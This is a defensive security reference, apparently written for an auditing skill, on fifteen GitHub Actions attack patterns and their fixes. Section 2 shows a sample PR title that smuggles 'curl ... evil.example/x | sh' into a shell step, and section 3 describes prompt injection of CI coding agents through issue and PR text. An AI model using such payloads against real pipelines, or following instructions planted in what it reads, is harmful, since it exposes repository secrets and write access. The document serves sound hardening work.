# GitHub Actions attack patterns

Worked in the order step 3 of the skill checks them, which is roughly the order they are exploited in practice. Each entry: what it looks like, who can trigger it, what they leave with, and the fix. A pattern without the second and third halves is a style note — rank it by the trust map, not by this list.

## Contents

1. Untrusted code under a privileged trigger
2. Expression injection into shell and scripts
3. AI agent steps
4. Environment-file injection
5. Artifact and cache poisoning
6. Installs that skip the lockfile
7. What is tested is not what ships
8. Renamed and released names
9. Token scope
10. Credentials persisted into the workspace
11. `secrets: inherit`
12. Self-hosted runners
13. OIDC trust policies
14. Bot-identity checks
15. Attacker-controlled contexts

## Verdicts

Every check ends in one of four marks per workflow: **found**, **absent**, **not applicable**, or **needs owner check**. The last is for a control that lives outside the repository — a cloud trust policy, a runner's isolation, a registry setting — and is required for the path to work or to be blocked. It carries no severity: name the exact fact and where the owner can see it. Guessing a host default in either direction is how an audit is confidently wrong.

---

## 1. Untrusted code under a privileged trigger

**Looks like:**

```yaml
on: pull_request_target
jobs:
  preview:
    steps:
      - uses: actions/checkout@<sha>
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm ci && npm run build
```

`pull_request_target` runs in the **base** repository's context: secrets are present and `GITHUB_TOKEN` can write. `pull_request` from a fork gets neither. Checking out the head ref under `pull_request_target` and then running anything that reads the checkout — `npm ci` (install scripts), `make`, a test runner, a local `uses: ./` action, even a linter with a plugin config — executes the fork's code with the base repository's credentials.

The same shape appears under `issue_comment` (a `/deploy` or `/test` comment bot that checks out the PR head) and under `workflow_run` (a privileged follow-up that checks out or executes what the PR-triggered run produced).

**Who:** anyone who can open a pull request, which on a public repository is anyone with an account. Fork-PR approval settings do **not** gate `pull_request_target` — it runs without approval.

**Leaves with:** every secret the job names, and a write token for the repository: push to unprotected branches, create releases, poison caches.

**Fix:** use `pull_request` when the job needs the PR's code and no secrets. When it needs both — a preview deploy for fork PRs — split it: an unprivileged `pull_request` workflow builds and uploads an artifact, and a `workflow_run` workflow downloads it, treats it strictly as data (section 5), and deploys. A label-gated `pull_request_target` (`if: contains(github.event.pull_request.labels.*.name, 'safe-to-test')`) is a maintainer review step, and it is only as good as the review: the label must be removed on every new push, or the reviewed commit is not the one that runs.

## 2. Expression injection into shell and scripts

**Looks like:**

```yaml
- run: echo "Checking ${{ github.event.pull_request.title }}"
- uses: actions/github-script@<sha>
  with:
    script: console.log("${{ github.event.issue.body }}")
```

`${{ }}` is substituted into the script text **before** the shell parses it. A PR titled `a"; curl -sSfL https://evil.example/x | sh; echo "` is a command. Quoting inside the template does not help — the attacker supplies the closing quote.

**Who:** anyone who can set the text — see section 15 for the contexts. A branch name is enough: `github.head_ref` is attacker-chosen and may contain `$(…)` and backticks.

**Leaves with:** whatever the job can reach. Under `pull_request` from a fork that is a read token and no secrets; under any privileged trigger it is everything.

**Fix:** pass the value through the environment, where the shell treats it as data:

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Checking $TITLE"
```

In `github-script`, read `context.payload.pull_request.title` rather than templating it into the script. Inputs to `workflow_dispatch` and `workflow_call` are attacker-controlled when the caller is.

## 3. AI agent steps

**Looks like:** a workflow that runs a coding agent or an LLM review action on `issues`, `issue_comment`, `pull_request_target` or `pull_request` events, with a shell or file-writing tool, a write-scoped token, or a secret in its environment.

The agent reads text an outsider wrote — the issue body, the PR description, review comments, the diff, and every file in the checkout, including the repository's own agent instruction files on the PR head. Any of it can carry instructions, and an agent with tools follows instructions. This is section 2 with a model in place of the shell: there is no quoting fix, because the input is meant to be read as language.

**Who:** anyone who can write the text the agent reads. On a public repository that includes the PR author and every commenter.

**Leaves with:** whatever the agent's tools can reach — the token, the secrets in its environment, a push, a comment that leaks either.

**Fix:** decide what the agent may do from who triggered it, not from what it was asked.

- Give the agent job the model credential and nothing else: no deploy or registry secrets, `permissions:` at `contents: read`, no `id-token`.
- Give it read-only tools. If it must act, have it write its output to a file, and post or apply that output from a separate job that treats it as data.
- Take the agent's configuration and instruction files from the base ref, never the PR head, so a change cannot rewrite its own review.
- Gate privileged runs on the actor: `github.event.comment.author_association` (or the PR's) in `OWNER`, `MEMBER`, `COLLABORATOR` before any tool beyond reading runs.
- Set a job timeout, and treat a review that did not finish as failed rather than passed.

## 4. Environment-file injection

**Looks like:** `echo "VERSION=${{ github.event.pull_request.title }}" >> "$GITHUB_ENV"`, or writing any untrusted value to `$GITHUB_ENV`, `$GITHUB_PATH` or `$GITHUB_OUTPUT`.

A newline in the value starts a new variable. An attacker who can set `LD_PRELOAD`, `NODE_OPTIONS`, `BASH_ENV` or `PATH` for every later step controls those steps, including ones that never touch the input.

**Fix:** do not write untrusted values to the environment files. If a later step needs the value, pass it as a step output read through `env:` (section 2), and reject values containing newlines. `ACTIONS_ALLOW_UNSECURE_COMMANDS: true` anywhere re-enables the deprecated `::set-env` workflow command and is a finding on its own.

## 5. Artifact and cache poisoning

**Artifacts.** A `workflow_run` workflow that downloads an artifact from a PR-triggered run is reading attacker-produced bytes. Unzipping it over the workspace can overwrite scripts the privileged job then runs; reading a file from it into `$GITHUB_ENV` is section 4; `gh pr comment --body-file` from it is fine. Treat every artifact from an untrusted run as data: extract to a separate directory, validate the shape, never execute or source it.

**Caches.** A cache written by a job running untrusted code can be restored by a later privileged job if their keys and scope overlap. A `pull_request_target` job runs in the base branch's cache scope, so a poisoned cache it saves is restored by release workflows on that branch. Release and publish jobs should not restore caches that untrusted jobs can write; where the build needs speed, key release caches so that nothing untrusted can produce the key.

## 6. Installs that skip the lockfile

**Looks like:** `npm install` (not `npm ci`), `yarn install` without `--immutable` or `--frozen-lockfile`, `pnpm install --no-frozen-lockfile`, `pip install -r requirements.txt` without `--require-hashes`, `cargo build` without `--locked`, `bundle install` without frozen mode — in a CI, container or release build.

An install that may re-resolve takes whatever the registry serves at that minute, so a dependency compromised after the lockfile was reviewed lands in the build without any change to the repository. The lockfile is only a control when the install fails on a mismatch.

**Who:** whoever can publish a version of any dependency, direct or transitive, in the range the manifest allows.

**Leaves with:** code execution in the job at install time through lifecycle scripts, and code in the artifact.

**Fix:** frozen mode in every build that ships or holds credentials, against the one lockfile for that target. In jobs that hold publish credentials, skip lifecycle scripts where the build allows it (`npm ci --ignore-scripts`). Which dependencies are reachable and which versions to move to is `dependency-audit`'s work; the install command in the pipeline is this skill's.

## 7. What is tested is not what ships

**Looks like:** a release job that rebuilds instead of promoting the artifact the test job built; an image pushed and deployed by tag (`app:latest`, `app:v1.4`) rather than by digest; a deploy that re-resolves "the latest build of main"; a release triggered by any `v*` tag on a repository where anyone with push access can create one.

Each review, test and approval in the pipeline refers to a name. If the name can be pointed at different bytes between the check and the publish, the check proved nothing about what shipped.

**Provenance and signatures** are the same question one step later. `npm publish --provenance`, `actions/attest-build-provenance` and `cosign sign` produce evidence; a finding exists only where a consumer relies on that evidence without verifying it — `gh attestation verify` or `cosign verify` with the expected repository, workflow and OIDC issuer pinned, against the digest in hand. A signature checked without checking *who* signed is a signature from anyone.

**Who:** anyone who can write between the check and the publish — a parallel job, a tag creator, a registry account.

**Fix:** build once, record the digest, and have every later step — test, scan, sign, publish, deploy — name that digest. Protect release tags with a ruleset. Verify provenance at the consumer with the signer identity pinned, and fail closed on a missing statement.

## 8. Renamed and released names

**Looks like:** `uses: oldorg/action@v2` where `oldorg` renamed or deleted itself; `curl https://raw.githubusercontent.com/someone/tool/main/install.sh`; an image from a registry namespace, an npm scope or a storage bucket that the project used to own.

GitHub redirects a renamed repository, so the workflow keeps working and nobody notices. When the old name is registered again, the reference resolves to the new owner. GitHub retires the names of popular renamed repositories, not all of them.

**Check:** `gh api repos/OWNER/REPO` for every external `uses:` owner. A response whose `full_name` differs from the reference means it was renamed — rewrite the reference to the current name. A `404` means the name may be free for anyone to take; treat a tag-pinned reference to it as **critical**. A SHA pin limits the damage — a commit that does not exist in the new owner's repository will not resolve — but the job then fails or is "fixed" by someone re-pinning to the new owner's code.

**Fix:** reference current names only, pin by SHA, and remove references to anything the project no longer owns before releasing the name.

## 9. Token scope

**Looks like:** no `permissions:` block anywhere, or `permissions: write-all`.

Without a block, `GITHUB_TOKEN` gets the repository's or organization's default — read-only for most repositories created since early 2023, write for many older ones and for any org that changed it. Read the actual default (`references/pinning.md`, settings section) instead of assuming.

**Fix:** a top-level block that grants nothing, and per-job grants for exactly what each job does:

```yaml
permissions: {}
jobs:
  release:
    permissions:
      contents: write   # create the release
      id-token: write   # OIDC to the registry
```

Once any scope is listed, every unlisted scope is `none`. A job that only checks out code needs `contents: read`.

A missing `permissions:` block on its own is hardening, not a vulnerability. It becomes a finding when the trust map shows a path for an untrusted actor to reach a privileged action with the token — rank it there, by that path.

## 10. Credentials persisted into the workspace

`actions/checkout` writes the token into `.git/config` by default (`persist-credentials: true`) so later `git push` works. Any step that runs untrusted code can read it, and any step that uploads the workspace as an artifact publishes it — public repositories serve artifacts to anyone.

**Fix:** `persist-credentials: false` on every checkout that does not push, and never upload the repository root as an artifact.

## 11. `secrets: inherit`

A caller that invokes a reusable workflow with `secrets: inherit` hands it every repository and organization secret the caller can see, whether it uses them or not. If the reusable workflow lives in another repository, its owners now hold your secrets on every run.

**Fix:** pass named secrets explicitly, and pin the reusable workflow's `uses:` to a SHA like any action.

## 12. Self-hosted runners

On a public repository, a fork PR running `pull_request` on a self-hosted runner executes a stranger's code on your machine. On a persistent runner it can leave a process behind that reads the next job's secrets, or reach the network the runner sits in.

**Fix:** no self-hosted runners for public repositories unless they are ephemeral (one job, then destroyed) and in a runner group that public repositories cannot use. For private repositories, check which runner groups each repository can reach — a runner provisioned for one sensitive repository is often available to the whole organization.

## 13. OIDC trust policies

`id-token: write` lets a job mint a token the cloud provider exchanges for credentials. The cloud side's trust policy decides which jobs qualify, and it is outside this repository — read it in the cloud account. The failure is a subject condition that is too wide: `repo:org/*` lets any repository in the organization assume the role, and `repo:org/app:*` lets any branch, tag or pull request of one.

**Fix:** match the subject to an environment or a protected ref (`repo:org/app:environment:production`, `repo:org/app:ref:refs/heads/main`) and pin the audience. An environment with required reviewers turns the deploy role into a role a reviewer approves.

When the trust policy cannot be read from where you are, the finding is **needs owner check**: no severity, the role ARN or provider named, and the exact condition the owner must confirm.

## 14. Bot-identity checks

`if: github.actor == 'dependabot[bot]'` is meant to auto-approve or auto-merge bot PRs. `github.actor` is whoever triggered the **latest** event, not who wrote the commits. An attacker who gets Dependabot to push to a branch they control can make it read `dependabot[bot]` on a PR whose code is theirs.

**Fix:** check the PR's author, `github.event.pull_request.user.login`, and do not grant privilege on a check that a re-run can change. Dependabot PRs already run with read-only tokens and Dependabot secrets only; a workflow that undoes that should be explicit about it.

## 15. Attacker-controlled contexts

Treat every one of these as untrusted text in sections 2 and 3:

- `github.head_ref`, `github.event.pull_request.head.ref`, `…head.label`, `…head.repo.default_branch`
- `github.event.pull_request.title`, `…body`
- `github.event.issue.title`, `…body`
- `github.event.comment.body`, `github.event.review.body`, `github.event.review_comment.body`
- `github.event.discussion.title`, `…body`
- `github.event.commits.*.message`, `…author.name`, `…author.email`
- `github.event.head_commit.message`, `…author.name`, `…author.email`
- `github.event.pages.*.page_name`
- `github.event.workflow_run.head_branch`, `…head_commit.message`, `…display_title`
- `inputs.*` from `workflow_dispatch` or `workflow_call`, when the caller is not trusted
- Any step output derived from the above
